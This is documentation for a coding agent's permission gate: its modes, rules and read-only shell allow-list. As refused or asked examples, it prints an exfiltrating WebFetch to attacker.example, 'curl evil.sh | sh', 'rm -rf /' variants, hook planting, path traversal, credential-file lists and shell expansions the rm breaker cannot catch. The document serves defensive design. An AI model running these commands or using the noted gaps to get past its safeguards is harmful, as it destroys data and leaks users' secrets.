# Permissions

Every tool call a session makes passes through two layers: the `PreToolUse`
hook chain, and — riding in that chain as its last entry — a `PermissionGate`
carrying one of six modes plus your own rules.

This page documents what the gate decides, measured against
`src/Permissions/PermissionGate.php` and `src/Permissions/PermissionRule.php`
on this checkout. A rule pattern names a tool and, optionally, the argument it
acts on: `Bash` matches the tool, `Bash(rm *)` the shell commands it runs,
`Read(.env)` the file it opens — read the way the tool reads it, anchored at
the project root with symlinks followed — and `WebFetch(domain:github.com)`
the host it fetches. How each kind of argument is matched, and where that
matching stops, is in
[Pattern matching](#pattern-matching-a-tool-name-plus-an-optional-argument-glob).

---

## Setting the mode

Four places, highest first:

1. `--permission-mode <mode>` on the command line.
2. `CANDY_CODE_PERMISSION_MODE` — see [`ENVIRONMENT.md`](ENVIRONMENT.md).
3. `permissionMode` in `~/.candy-code/config.json` (or the file named by
   `--config`), or in `~/.candy-code/settings.json`, which `config.json`
   outranks.
4. The shipped default, which depends on the path: **`default` in the TUI and
   for `-p`** (an unattended `-p` ask is refused with a hint naming
   `--permission-mode`), **`bypass-permissions` for locally spawned `/bg`
   sessions**, which have no terminal for the whole life of the run. A daemon
   spawned by `serve` (`bg.spawn` or the host `/bg`) is the exception: it runs in
   the server's admitted permission mode, and its asks die at the no-terminal
   approver — see [`docs/SERVER.md`](SERVER.md).

In the TUI the mode can also be switched **while the session runs**:
`Alt+M` toggles `plan` — into it from any mode, and back out to the mode it
was entered from (`default` when the session started in `plan`) — and
`/permissions` opens the list of modes (choosing bypass there asks once more), and `/permissions mode <name>` switches to any of `default`, `accept-edits`,
`plan` and `auto`, plus `bypass-permissions` since the 2026-10-06 ruling —
the command is typed by the human with their own hands, so the switch is by
construction the user's explicit choice; it prints a loud warning and keeps
only the deny-rule + `rm -rf /` + policy-self-grant floor — under bypass the
guard hooks stand down and `Ask`-class rules answer allow (2026-10-06 ruling). `dont-ask`, which answers every
question by silently denying, switches only when the session was launched in
it — `PermissionGate::launchMode()`. Every permission prompt names the mode that
asked and both ways to change it (`mode: default · Alt+M plan · /permissions
mode <name>`, shortened on a narrow terminal), and so does `/permissions report`. The switch
replaces the gate in both places a turn reads it — the hook chain's
`PermissionGateHook` and the engine backend's copy — keeping your rules and
the session's "always allow" grants (`PermissionGate::withMode()`), and
`/permissions report` then names the source as `Alt+M, this session` (or
`/permissions mode, this session`). It applies
between turns only: a running turn keeps the gate it forked with, so `Alt+M`
mid-turn is refused with a notice, and a `/permissions mode <name>` typed
mid-turn waits in the queue and switches when the turn ends. Nothing is written to a settings file; the
next launch starts from the four places above. The agent is told once, by a
system row in the conversation naming the old mode, the new one and what the
new one allows; a second switch before anything is sent replaces that row
instead of adding one, and switching straight back removes it. Any mode other
than `default` is shown on the status bar.

An **unrecognised** value stops the launch with exit 2 rather than being
ignored: silently discarding a mode you set on purpose would run the session
under one you did not choose. An empty value counts as unset.

The TUI asks because it can: every `Ask` — on `Chat`'s own tool path and on
the engine path, whose forked turn puts the question up its two-way frame
channel — becomes the y/n/a modal, and `/rewind`'s workspace checkpoints sit
behind whatever you allowed. Until both of those landed the TUI started in
`bypass-permissions` too, because an asking mode refused engine-path writes
instead of prompting. A `Task` sub-agent run in a parallel batch asks too: its
question is relayed through the turn and lands in the same modal (see
[`Ask` needs somewhere to ask](#ask-needs-somewhere-to-ask)).

The `-p` console path is on the asking side too: its approver asks on stderr at
a terminal and **refuses** without one, so an unattended `-p` run in CI refuses
the first tool call that would ask rather than silently allowing it (name
`--permission-mode` to change that). The path that keeps the permissive default
is a locally spawned `/bg` daemon: it has no terminal for the whole life of the
run, so an asking default there would refuse every edit. With no
`permissionRules` configured `bypass-permissions` now decides *less* than
having no gate (2026-10-06 ruling): the built-in guard hooks stand down before
it — `ConfirmRemoveHook` stops asking, the secret and file-class rows of
`ProtectFilesHook` stop refusing, and `Ask`-class rules answer allow — while a
bare chain with no gate enforces all of it. What still refuses in bypass is the
floor: the `rm -rf /` circuit breaker, explicit `Deny` rules, and the
policy-self-grant writes (`.candy-code/hooks.yaml`, `config.json`,
`.git/hooks/`, `.git/info/`) that keep the mode switch itself out of the
model's reach. What the gate buys is that this is all reachable and
configurable. `candy-code doctor` names both defaults when
nothing is configured. (The doctor roster itself reflects this: the asking
`default` for the TUI and `-p`, and `bypass-permissions` for a locally spawned
daemon only.)

One hook promise survives the blanket grant: a hook rostered via
`HeadlessPermissionPrompt::requireUnattendedAnswer()` keeps its exit-3 ASK out
of bypass — with no terminal it fails closed to a refusal (the refusals row
carries the unattended qualifier), at a terminal the real question is put. PHP-registered hooks can opt in today; a settings-file key for the
same roster is a pending seam.

Headless runs are also capped: `-p`/`-e` honour `CANDY_CODE_MAX_COST` (settings
key `maxCostUsd`) — an invalid value exits 2 with `error.type` `usage` before
any request; a mid-run breach emits one refusals row `{tool: turn, kind:
budget}` (message `host.spend.mid_turn`) and the turn settles without further
provider calls; JSON output still exits 0.

### A sub-agent's mode

A `Task` sub-agent runs in the session's mode: what the session does without
asking, its agents do without asking, in the turn and in the background. In
`accept-edits` an agent's edits inside the project are not asked about. A
preset that names a `permissionMode:` runs under the **stricter** of the two —
never the wider, and `permissionMode: default` is such a name: its agent asks
for each edit in an `accept-edits` session too, and the question says that the
preset's mode asks. There is one amendment: a `bypass-permissions` **session** passes `bypass-permissions`
down to every sub-agent regardless of what the preset asks, because bypass is
allow-all by construction and a human who launched the session in it chose
that for the whole tree of work; the preset's tool grants still scope which
tools exist, and the breaker/deny-rule/policy floor still refuses. A
background (`--resume`-daemon) delegation inherits the same way, and its daemon
judges by the rules of the session's own launch, those of the file `--config`
named among them, and starts in the mode the session is in at that moment
([`BACKGROUND.md`](BACKGROUND.md#background-sessions)). The session's gate judges every
call the sub-agent makes, exactly as it judges the caller's own; when the preset
asks for a stricter mode, the sub-agent's own gate (`AgentManager::createSubAgent()`,
built for that mode) judges each call as well, and both must allow it. So a
`permissionMode: plan` reviewer is denied a write that a `default` session would
only have asked about, and `permissionMode: bypass-permissions` under a `default`
session changes nothing — each write still asks. Strictness runs
`bypass-permissions` < `auto` < `accept-edits` < `default` < `plan` <
`dont-ask` (`PermissionMode::strictness()`). The preset's gate rides the
sub-agent's reserved `subagent-grant` hook, so it is applied on a turn with hooks
switched off and cannot be disabled. A foreign preset (`.claude/agents`,
`.opencode/agents`) keeps the `permissionMode:` it was written with — the field
is parsed and stays visible on the imported preset — but `Agent::fromPreset()`
gates that one field on the preset's source, so a foreign preset's sub-agent
that asks for `plan` or `dont-ask` runs under `default`, one that asks for
anything else runs in the session's mode, and a native (`.candy-code/agents`)
preset rides through with its own mode (see
[`AGENTS_AUTHORING.md`](AGENTS_AUTHORING.md#which-fields-reach-the-roster)).

A workflow task that names `preset: <name>` gets the same ruling: its agent
runs under the session's rules in the preset's mode only when that mode is
stricter than the session's, a `bypass-permissions` session keeps bypass,
and the stricter gate rides the stage agent's grant hook (see
[`WORKFLOWS.md`](WORKFLOWS.md#preset-runs-a-task-as-an-agent-preset-effort-sets-its-reasoning-effort)).

One call is exempt from all of it: a workflow stage agent's `StructuredOutput`
call — the per-run tool through which a stage with an `outputSchema` hands in
its answer — skips the gate, the stage's grant hook and every `PreToolUse`
hook, in every mode. It writes nothing; it is the run's answer, and an
unlisted tool that asks or is refused would strand a non-interactive stage.
`Runtime::gate()` recognises it by tool *instance*, never by name, so a user
or MCP tool that happens to be named `StructuredOutput` is gated like any
other (see
[`WORKFLOWS.md`](WORKFLOWS.md#outputschema-gives-a-stage-a-structured-verdict)).

---

## The six modes

`PermissionGate::decide()` runs three steps in this order:

```
0. rm -rf / | rm -rf ~ circuit breaker      →  Deny, unconditionally
1. permissionRules — trusted-project deny/ask first, then yours — first match wins   →  Allow | Deny | Ask
2. the mode's evaluator
```

Step 0 runs **before** rules and before the mode, so no `allow` rule and no
mode — `bypass-permissions` included — can talk the gate into a self-destruct.
It judges the words the shell will actually run, not the raw text: the command
line is tokenised with quote removal (`Permissions\ShellWords`), so a quoted flag
(`rm '-rf' ~`, `rm "-rf" /`, `rm $'-rf' /`) is a flag. It is tolerant of flag
reordering (`-fr`), flag splitting (`-r -f`), flags after the operand
(`rm ~ -rf`), long forms and their GNU abbreviations (`--recursive --force`,
`--rec --forc`), `--no-preserve-root` riding along, `--`, an `rm` spelled
`/bin/rm` or `\rm` or behind `sudo`/`env`/`timeout`/an assignment, and a
subshell or any control operator around it. It checks **every** operand, and
normalises each: `/`, `//`, `/.`, `/*`, `~`, `~/`, `~/.`, `~/*`, `$HOME`,
`${HOME}`, `"$HOME"` and `$HOME/` all count as root-or-home. A line the
tokeniser cannot parse (an unterminated quote) is still judged on its raw
tokens. What it cannot see is anything that needs the shell to *expand*
first — `$(echo rm) -rf /`, `x=-rf; rm $x /`, `bash -c '…'`, `eval`, aliases,
`find / -delete` — so it remains a guard rail, not a containment boundary.
(The quoted-flag spellings, a second target, `/*`, `~/` and
`$HOME` were all **allowed** under `bypass-permissions`.)

It fires for `Bash` **and** `PtyRun` alike: `PtyRun` hands its `command` to the same
`/bin/sh -c`, so `PtyRun{command: "rm -rf ~"}` is refused at step 0 exactly as
`Bash`'s is — reaching for the interactive driver is not a way around the floor.
It reaches the typed half too: each decoded line of a `ShellSend`
`keys` template runs the same word-floor check, so `rm -rf /<Enter>` typed into an
interactive background shell is refused at step 0 like the direct call — and a
`PtyRun` step already ran it the same way, which is why typing a destructive line
was never a detour around this breaker.

<!-- tools:classes:begin -->
Three name classes drive the evaluators. Each built-in tool declares its class in its `#[BuiltInTool]` attribute, and `Tools\Catalog\ToolCatalog` reads them:

- **read-only**: `Read`, `Glob`, `Grep`, `Skill`, `Lsp`, `RepoMap`, `Ls`, `ShellOutput`, `mcp_list`, `skills_search`, `BoardRead`
- **write-capable**: `Bash`, `Edit`, `Write`, `Workflow`, `ApplyPatch`, `PtyRun`, `ShellStop`, `mcp_call`, `SkillWorkshop`, `Script`, `ShellSend`, `NotebookEdit`, `PlanQueue`, `Task`, and anything starting `mcp__` or `client__`
- **no-ask** (allowed in every mode; they write only harness-owned state): `Memory`, `Prune`, `Todo`, `Compress`, `Recall`, `Team`, `AskUser`, `PlanExit`, `SendMessage`, `Subagents`, `InterruptAgent`, `Advisor`, `Canvas`, `BoardPost`

Note what is in *none* of these lists: `WebFetch`, `WebSearch`, `doctor`, `GenerateImage`, `GenerateVideo` and `Schedule`.
<!-- tools:classes:end -->
They fall through to each mode's default arm — `Ask` under `default`,
`accept-edits` and `plan`, `Deny` under `dont-ask`.

**`Script` asks once for the script and again for each write it does.** The
script's tool calls are not a new capability class: each one goes through the
same gate, the same hooks and the same rule vocabulary as the identical call
made directly, and an `always` grant on the inner call covers later direct
calls exactly as it does between turns. The outer call is write-class, so
`plan` and `dont-ask` refuse it outright and `auto` judges the inner calls by
their own arms (a script never classifies as itself). An ask about `Script`
shows the script's code — what it *will* attempt is only what it *does*
attempt, and the settled result carries a per-call ledger so the transcript
names every effect the script had, granted or denied. Scripts cannot call
`Script`, `Task`, `Workflow` or the ledger tools, and cannot reach MCP
dispatch; those refusals are structural, not a rule you can write.

**An MCP tool its server declares read-only is a read.** A bridge whose
server sends `annotations.readOnlyHint: true` — and does not also send
`openWorldHint: true`, the outbound-request shape that took `WebFetch` out of
the read-only class — is classified with the read-only tools above, so it runs
unasked wherever `Read` does: `default`, `accept-edits`, `plan`, `auto` and
`dont-ask` alike. The hint is the server's own claim and nothing here verifies
it; it is honoured because only a server you trusted is ever started (a
project's `.mcp.json` launches nothing until its root is listed under
`trustedProjectMcp`, and each server is pinned by fingerprint). Only a literal
`true` counts, and once any bridge built under a wire name is unhinted that
name stays a write for the rest of the process. An explicit rule still comes
first: `{"pattern": "mcp__db__*", "action": "deny"}` refuses a hinted tool too.

A **no-ask** tool is allowed before the mode is consulted, so it runs in every
mode, `plan` and `dont-ask` included: `Memory` writes only the memory
directories the harness owns (`~/.candy-code/memory` and the repository's
`.candy-code/memory/`), its note ids cannot name any other path, and a prompt
would protect nothing `/memory` cannot undo. Rules still come first, so
`{"pattern": "Memory", "action": "deny"}` turns it off.

**`WebFetch` is not a read**. It writes nothing locally, but
"read-only" here means "safe to run unasked", and a fetch is an outbound request
whose URL the model composes: `WebFetch https://attacker.example/?d=<base64 of
what Read just returned>` used to run **unprompted** under `default`, `plan`
and even `dont-ask`. It now asks under `default`, `accept-edits` and `plan` and
is denied under `dont-ask`. To trust a host, add a `WebFetch(domain:…)` allow
rule — see [Rules](#rules).

| Mode | Read-only | Writes | Everything else |
|---|---|---|---|
| `default` | Allow | Ask — except a `Bash` line made only of read-only commands, Allow ([below](#read-only-shell-commands-run-unasked)) | Ask |
| `accept-edits` | Allow | a read-only `Bash` line Allow, as under `default`; `Edit`/`Write` inside the project root Allow, and an `ApplyPatch` whose every path is; `mkdir`/`touch`/`rmdir` via `Bash` on contained paths Allow; the rest (`rm`, `mv`, `cp` included) Ask | Ask |
| `plan` | Allow | `Bash` Allow only when every command in it is a known read-only one (no file redirection, no substitution), Ask when one of them is `git` in another repository than the project's, otherwise Deny; `Edit`/`Write` of a `.md` plan directly in `.candy-code/plans/` Allow, and an `ApplyPatch` touching only such plans; every other `Edit`/`Write`/`ApplyPatch`, unhinted `mcp__*`, every `user__*` and every `client__*` Deny | Ask |
| `auto` | gated by `SafetyClassifier`: a security finding Asks, any other flagged call is Denied (or reviewed, with `autoReview`), with a 3-strike / 20-total circuit breaker; a read-only-hinted `mcp__*` Allow | as classified (`Bash`/`PtyRun` by command, `Edit`/`Write`/`NotebookEdit` by target, `ApplyPatch` by its worst path); unhinted `mcp__*`, every `user__*` and every `client__*` Ask | as classified (`WebFetch` by its URL) |
| `dont-ask` | Allow | Deny | Deny |
| `bypass-permissions` | Allow | Allow | Allow |

### Read-only shell commands run unasked

Under `default` and `accept-edits`, a `Bash` line made **entirely** of
read-only commands runs without asking — alone, or as a chain or pipeline of
them (`|`, `&&`, `||`, `;`, newlines) — and shows only its normal tool row.
The model re-shapes the same exploration every time
(`cd /repo && ls -d */ | head -80 && echo "---GIT---" && git log --oneline -3`),
so no remembered grant could cover it; this does. One list,
`Permissions\ReadOnlyCommands`, is also what `plan` runs its shell commands
against, so the two cannot drift.

**The commands.** `ls`, `pwd`, `cat`, `head`, `tail` (`-f` included), `wc`,
`file` (not `-C`), `stat`, `du`, `df`, `tree` (not `-o`/`-R`), `echo`,
`printf` (not `-v`), `true`, `false`, `which`, `whereis`, `type`, `id`,
`whoami`, `date` (display forms only), `uname`, `nproc`, `free`, `uptime`,
`env` and `printenv` **with no
arguments** (`env rm x` runs `rm`), `grep`/`egrep`/`fgrep`, `rg` (not
`--pre`), `ag` (not `--pager`), `find` (not `-exec`, `-execdir`, `-ok`,
`-okdir`, `-delete`, `-fprint*`, `-fls`), `sort` (not `-o`, `-T`,
`--compress-program`), `uniq` (at most one operand — a second is written),
`cut`, `tr`, `column`, `nl`, `diff`, `cmp`, `comm`, `basename`, `dirname`,
`realpath`, `readlink`, `jq`, `fold`; `sed` with a script that only reads
([below](#sed-and-loops)); `awk`/`gawk`/`mawk` with a simple inline program
([below](#sed-and-loops)); `git` read subcommands only — `status`, `log`,
`show`, `diff`, `blame`, `shortlog`, `rev-parse`, `rev-list`, `ls-files`,
`ls-tree`, `describe`, `cat-file`, `grep` (not `-O`), `branch` and `tag` in
their **list** forms (no `-d`/`-D`/`-m`/`-c`, no name to create),
`remote [-v]`/`get-url`/`show`, `config` with `--get*`/`--list` — and none of
them with `--output`, or a global option other than `--no-pager` (`-C`,
`-c`, `--git-dir` refuse); `php -l <files>`; `composer show`/`info`/`validate`;
`npm ls`/`list`/`view`/`info`. A command must be spelled literally:
`/bin/ls`, `l?`, `$CMD` or a `FOO=1` prefix is not on the list.

**Their options.** For the commands that can also write, run a program or reach
another host (`find`, `sort`, `uniq`, `tree`, `file`, `rg`, `ag`, `git`,
`composer`, `npm`) the options are a list of what is allowed
(`Permissions\ReadOnlyOptions`): any other one asks, and so does an abbreviated
long option (`--out` for `--output`). `git` therefore asks for `--ext-diff`,
`--textconv`, `--show-signature` and `config --file`; `npm view` takes a package
name with a version or tag, not a URL, a `user/repo` or a directory, and no
`--registry` or `--userconfig`; `git remote show` takes the name of a remote
your repository has configured.

<a id="sed-and-loops"></a>
**`sed`** is on the list with its script **parsed**, not pattern-matched
(`Permissions\SedCommand`): `sed -n '1,40p' f`, `… | sed 's/^use //'`,
`sed -e 's/a/b/' -e '/x/d'` run unasked. Refused: `-i`/`--in-place` in any
spelling (`-ni`, `--in`, after the script), `-f`/`--file` (a script this
check never sees), the `w`/`W` commands and the `s///w` flag (they write a
file), GNU's `e` command and `s///e` flag (they run a shell command), any
option off the short allow-list (`-n`, `-e`, `-E`/`-r`, `-s`, `-u`, `-z`, their
long names, `--posix`, `--debug`, `--sandbox`), and any script the parser
cannot read — an unknown command, extra text after one, or a regex whose
`[…]` bracket would make GNU and BSD sed disagree on where it ends.

**`awk`, `gawk` and `mawk` are read-only only for simple inline programs**
(`Permissions\AwkCommand`), and the check is strict because awk is a
language: `awk '{print $1}' f | sort | uniq -c` and
`awk -F: '$3 > 1000 {print $1}' users.txt` run unasked. Options are `-F`,
`-v NAME=VALUE` and `--` only (`-f`, `-i`, `--exec`, mawk's `-W`, gawk's
profile/dump options ask), and the program is refused when it holds
`system`, `close`, `fflush` or `@` (`@load`, `@include`, indirect calls)
anywhere, a `|` that is not half of `||` (pipes, `|&`), `getline` with any
`<`, or a `>` that is not provably a comparison — a `>` counts only in a
program with no quotes, `/`, `\` or `#` (so braces and parentheses can be
counted exactly), and only outside every `{…}` or inside `(…)`. When unsure,
it asks.

**Loops.** A `for NAME in WORD…; do …; done` or
`while [IFS=…] read [-r] NAME…; do …; done` (fed by `< file` or a pipe) runs
unasked when **every** command of its body is read-only, and so does an
`if …; then …; [elif …;] [else …;] fi` inside or around one; loops nest.
`for f in src/*.php; do wc -l "$f"; done` and
`git log --format=%h -9 | while read -r h; do git show --stat "$h"; done`
qualify, and so does a loop that **opens** the names a listing gives it:
`grep -l x src/* | while read -r f; do head -3 "$f"; done`. Names out of
anything else ask ([which](#reads-inside-the-project)). The
list may hold words and globs but no command substitution
(`for f in $(ls)` asks), and the body may read **only the loop variables**
(`$f`, `"$f"`, `${f}` — `$HOME`, `$1`, `$@` in a body ask). When every list
word is literal (`for d in sugar-core sugar-forms`) the body is judged once
per value, as each iteration will run. When the values are not known (a
glob, `read` input), a command that checks its arguments (`sed`, `sort`,
`git`, `find` …) accepts the variable only **double-quoted** and only where
it cannot become an option — after a literal prefix (`"./$f"`), from a list
whose words cannot start with `-` (`src/*`, not `*`), or after `--` (not for
`find`) — and never as a sed script. Still asking: a body command off the
list, a writing redirection anywhere (`done > out` included), a `cd` in a
body, a loop variable re-bound by an inner loop, one named after something bash
or a program obeys (`PATH`, `IFS`, `HOME`, `LC_ALL`, `GIT_PAGER`, `LD_PRELOAD`,
any name in the environment the shell is started with), `until`, `case`, `select`,
`while` on anything but `read`, `for ((…))`, and a loop in the background.

**Setting a variable** any other way follows the same rule for names.
`echo x {log}</dev/null`, where bash stores a descriptor's number in `log`,
runs unasked; `{PATH}</dev/null` asks, because the `ls` after it would be
the project's own. Arithmetic (`((…))`, `$((…))`, `$[…]`) always asks: it can
assign through the value of any variable it reads. After a command you granted
that sets such a name (`printf -v PATH …`, `read HOME`, `export PATH=…`), the
read-only commands behind it on the line are no longer covered by themselves.

**`cd`** is allowed only into an existing directory **inside the project**
(resolved like the leading `cd` an "always" grant strips — symlinks followed,
no `~`, no `-`, and with `CDPATH` set a bare relative name does not count);
after one `cd`, a further one must be absolute. `cd /etc && ls`,
`cd .. && ls` and bare `cd` ask.

**`git`** runs unasked only with the repository the project belongs to
(`Permissions\GitRepositories`): in the project, a directory of it, a linked
worktree (`cd .candy-code/worktrees/x && git status`) or a submodule. In a
directory with a `.git` of its own, or with the files of a bare repository
(`HEAD`, `objects`, `refs`), it asks, because the configuration of a repository
can name a program that even `git status` runs.

**What makes the whole line ask** (fail closed — anything not shown read-only
is a question, exactly as before): a command off the list (`xargs`, `tee`, `sh`, `python3 -c …`, `php artisan …`, `npm test`, …, so
`ls | sh` and `ls | xargs rm` ask); a writing redirection (`> f`, `>> f`,
`&> f` — `2>/dev/null`, `>/dev/null` and `2>&1` are fine); a command or
process substitution (`$(…)`, backticks, `<(…)`) or a `${…}` expansion other
than a plain `${name}` (`${x:=y}`, `${a[i]}`, `${x@P}` evaluate code); a
background `&`; a line that does not parse (an open quote, a here-doc);
`env` or `printenv` (the live environment is a credential dump the scrub only
half protects); a file outside the project
([below](#reads-inside-the-project)); a
file `protect-files` guards (`grep x .env`, `cat deploy.pem`, the credential
stores — `gh`'s `hosts.yml`, `.kube/config`, `.pgpass`, `.pypirc`,
`composer/auth.json`, the agent keychains — and the policy files); and
anything the `auto` classifier flags (`env | grep SECRET`).

<a id="reads-inside-the-project"></a>
**Reads inside the project.** The auto-allow grants the project's files;
machine-wide reads are a question (`Permissions\ReadTargets`). An absolute path
not under the root, anything under `$HOME`, `~name` and a `..` escape ask, as an
operand, as the value of an option (`grep -f/etc/x`) or after `<`. So does a
line whose words do not say which files it opens:

- a variable that is not a loop's (`cat $OLDPWD/x`; `echo $PATH` opens nothing
  and runs), a glob that can match `..` (`.*/x`), a brace expansion that makes
  such a path or more than 1,000 words, a word with a quoted glob or brace
  character beside a live one (`\[x]*`);
- an option a search tool is not known to have, because it decides which word is
  the pattern: in `grep -e. /etc/passwd` the first operand is a file;
- a script that names files or reads the environment: sed's `r` and `R` with a
  file outside the project or a name that is not plain (`r src/x` runs), awk's
  `ARGV`, `ARGC`, `SYMTAB` and `ENVIRON`, jq's `import`, `include`, `env` and
  `$ENV`, and jq's `-f` and `-L`;
- a loop over paths outside the project (`for f in /etc/pass*`);
- a `while read` loop that opens (`cat "$f"`, `< "$f"`) what it reads from the
  **contents** of something: `< list.txt`, `cat list |`, `grep` without `-l`, a
  file's lines or a command not named here can hold any path. A loop that only
  prints what it reads, or gives it to git, runs.

A `while read` loop over a **listing** runs (`Permissions\ListedNames`):
`grep`, `ag` or `git grep` with `-l` or `-L`, `rg -l` or `--files`, `find`,
`ls`, `git ls-files`, `git diff --name-only` and `git ls-tree --name-only`,
reading inside the project and told to print nothing beside names. `sort`,
`uniq`, `head`, `tail`, `cat` and `grep` may pass the names on; `sed`, `cut` and
`awk` make other text of them, and `2>&1` puts messages among them. It asks when

- a name it can list is a link out of the project. `grep -r`, `rg` and `find
  -type f` list no links; `ls`, `git ls-files` and `find` without `-type f` do;
- `read` would change a name: a blank at either end (unless `IFS=`), a backslash
  (without `-r`), a line break; or a name starts with `-`;
- it reads into two variables, which cuts names up.

The files a workflow run keeps of its stages count as inside the project
(`~/.candy-code/workflows/.running/<run id>.stages/`): `Read` opens them in
every session, and a command stage is handed their paths, as in
`wc -w {{report.capture}}`.

Symbolic links are followed first (`Permissions\ProjectLinks`), because a
repository can ship one to any place: a line asks when a file it names, a match
of its glob or a value of its `for` loop really is outside the project, or when a
command told to follow links (`grep -R`, `rg --follow`, `find -L`, `ls -LR`,
`du -L`, `diff -r`) would meet such a link below its directory. More than 20,000
entries to look at is a question too, but not for a loop over a listing without
links: there the names git tracks are looked at instead.

**What still wins.** It is a mode decision, so a configured `deny` or `ask`
rule (`{"pattern": "Bash(git log *)", "action": "deny"}`) comes first — it
sees the commands a loop body runs (`do git log …` is read as `git log …`) —
and the
hooks run before the gate at all — `protect-files` still refuses
`grep API_KEY .env`. The path scope above is the auto-allow's only: a bare
relative read inside the project is still one question fewer, `Read` keeps its
own judgement, and reading outside the project simply goes back to being
asked. `plan` keeps its own judgement (there a
`cd` may go anywhere); `auto` classifies as before; `dont-ask` still refuses
`Bash`.

**Switching it off.** `"permissions.autoAllowReadOnly": false` in your
`settings.json` or `config.json` (or the settings view) puts every shell line
to you again, from the next call. It is user-tier: a trusted project's
settings may switch it **off** but never back on over yours.

### `accept-edits`

The mode grants **edits**, and the grant was the other way round
until then: `Edit` and `Write` asked — a hard refusal wherever no prompt is
attached — while `rm ./src/Main.php` ran unprompted. Now:

- **The `Edit`, `Write` and `NotebookEdit` tools run without asking** when their `file_path` is
  strictly inside the project root and not under `.git`, `.candy-code` or
  `.mcp.json` (`Permissions\WritePathScope`). On the live tool loop and on a
  sub-agent's gate the gate is handed the root, so the path is resolved the way
  the tool resolves it: an absolute in-root path is fine, `../x`, `/etc/hosts`
  and `~/…` ask, and so does a symlink that points out of the project or onto
  `.git`. A gate with no root (an embedder that builds one without it) can only
  judge the spelling: a relative path that stays below the working directory
  is granted, an absolute one asks.
- **`ApplyPatch` runs without asking only when every path in the patch
  would** — each file it adds, updates, moves to or deletes, judged the same
  way. One path outside the root or under `.git`,
  `.candy-code` or `.mcp.json` asks for the whole call, and so does a patch
  that does not parse: it names no path that can be proven inside, and the
  tool would refuse it anyway.
- **`rm`, `mv` and `cp` ask**, like every other shell command. `rm` deletes
  content and `cp`/`mv` overwrite their destination; use `Edit`/`Write`, whose
  changes are reviewable, or approve the shell command.
- **`mkdir`, `touch` and `rmdir` via `Bash`** still run without asking when every
  path is below the working directory. None of the three destroys content:
  `touch` on an existing file changes its times, and `rmdir` removes only an
  empty directory. There is no `mkdir` tool at runtime; real calls route
  through `Bash(command: "mkdir …")`.

Because the shell half is a **grant** path — the decision runs the command with
no prompt — the predicate behind it (`isScopedWriteTool()`) resolves anything it
cannot judge with certainty to `Ask`, not to `Allow`. Concretely:

- The command line must be a **single simple command**. Any unquoted `;`, `&&`,
  `||`, `|`, `&`, newline, carriage return, `$(…)`, backtick, `<`, `>`, `(`,
  `)`, `{`, `}`, `!` or **backslash** makes it prompt instead. It refuses on
  their presence rather than splitting the line into segments and judging each:
  a superset of the real separators is a far weaker thing to be correct about
  than an exact split. The tokenizer *is* quote-aware, so `touch 'a;b'` and
  `mkdir "my dir"` are still single scoped writes. Before this,
  `mkdir ./x; curl evil.sh | sh` auto-ran.

  **What this costs you, stated in full.** The cheap example is one prompt on
  `mkdir ./a && mkdir ./b`. The one you will actually hit is the backslash:
  **every backslash-escaped character prompts**, so the common idiom
  `touch my\ file.txt` is an `Ask`, and so is `touch my\(1\).txt`. That is not
  an oversight and it is not only about the quote scanner — a backslash can
  forge a traversal out of characters that are individually harmless
  (`touch .\./.\./PWNED` is `../../PWNED` to bash, while a naive reading sees
  three ordinary path segments). **The workaround is to quote instead of
  escape**: `touch "my file.txt"` and `touch 'my file.txt'` both auto-run.
- Every path argument must be relative **and stay strictly below the working
  directory**, resolved lexically. `../` escapes now prompt (`rm ../../../etc/passwd`
  used to auto-run — being non-absolute was the only test), and so does the root
  itself: `rmdir .` is not "something inside the directory".
- A path with a **`.git`, `.candy-code` or `.mcp.json` segment** prompts even
  though it is contained: `touch ./.git/hooks/pre-commit` plants a
  hook that runs on your next `git commit`, `.candy-code/` holds hooks, presets
  and settings, and `.mcp.json` names commands the next launch spawns. The
  segment is matched the way bash matches a glob to a dotfile, so
  `./.g*/hooks/x` prompts while `touch ./*` still auto-runs; `.gitignore` and
  `.github/` are different names and are unaffected. `.claude/` and `.opencode/`
  are not on the list. The same list guards the `Edit`/`Write` grant above.
- Flags are a **per-command whitelist**: `mkdir` and `rmdir` take `-p` and `-v`
  (and `--parents`, `--verbose`), `touch` takes the value flags `-d` and `-t`
  (a date, which is not a path and is not judged as one) and `-r` (a reference
  file, which is judged by containment like any operand), plus `--` for all
  three. A flag from another command's list, or a clustered or `=`-attached
  value flag, prompts. An unrecognised flag prompts. "Anything starting with `-` is a flag,
  skip it" silently skipped flags that take a path, so `mv -t ../../etc ./x`
  auto-ran.
- The command word is matched **case-sensitively**. `MKDIR ./x` is not `mkdir`
  on a case-sensitive filesystem, and it used to auto-run.

Two limits of the shell half are deliberate and worth knowing. **Symlinks are
not resolved** — `touch ./link-pointing-outside` is spelled as a contained
relative path and is treated as one; resolving would mean touching the
filesystem and would still race the command being approved (the `Edit`/`Write`
grant *does* resolve, because those tools resolve the same way at use).
**Globs are not expanded** — `touch ./*` is judged as the literal token. Neither can introduce a command, which is what the
separator rule is for; brace expansion *can* name a parent (`{.,..}/x`), which
is why `{`/`}` are refused and `*`/`?`/`[` are not.

That last clause depends on the shell, and it is worth naming the dependency
rather than leaving it implicit. A glob is safe to judge literally because
approved commands are run through **bash**, which never returns `.` or `..` from
a pattern — so `./.*/` stays literal. Under `sh`/dash the same pattern expands to
`./../`, and a glob *would* escape the working directory. Anyone changing how
the `Bash` tool spawns its shell has to add `*`/`?`/`[` to the refused set at the
same time; there is a test that fails if the wrapper changes.

`plan` allows exploratory `Bash` **only when it can prove the command line is
read-only**, and denies everything else — including a line it cannot parse.
This is an allow-list, on purpose (`PermissionGate::isPlanReadOnlyBash()`,
The fix is recent). Until then `plan` ran every `Bash` call that three regexes did not
flag as a redirect: `echo x > f` was denied, but `echo x>f`, `echo x 2> f`,
`cat a >| f`, `sed -i …`, `rm src/main.php`, `git commit -am wip`,
`git push --force`, `curl -o f …` and `python3 -c "open('f','w')"` all **ran**.

A `Bash` call is allowed under `plan` when, after quote-aware tokenising
(`Permissions\ShellWords`), **all** of these hold:

- it parses completely (an unterminated quote, substitution or here-doc is
  denied);
- it contains no command or process substitution — `$(…)`, backticks, `<(…)`,
  `>(…)` — and no `${…}` / `$[…]` expansion (bash evaluates subscripts and
  `${x@P}` in ways that run a `$(…)` hidden in a variable's value; plain
  `$NAME` and `${NAME}` are fine);
- every redirection is harmless: an fd duplication (`2>&1`), an output
  redirection onto `/dev/null`, `/dev/stdout` or `/dev/stderr`, an input
  redirection (`< file`, except bash's `/dev/tcp/…`), or a here-string. Any
  output redirection onto a file is denied **in every spacing and form**
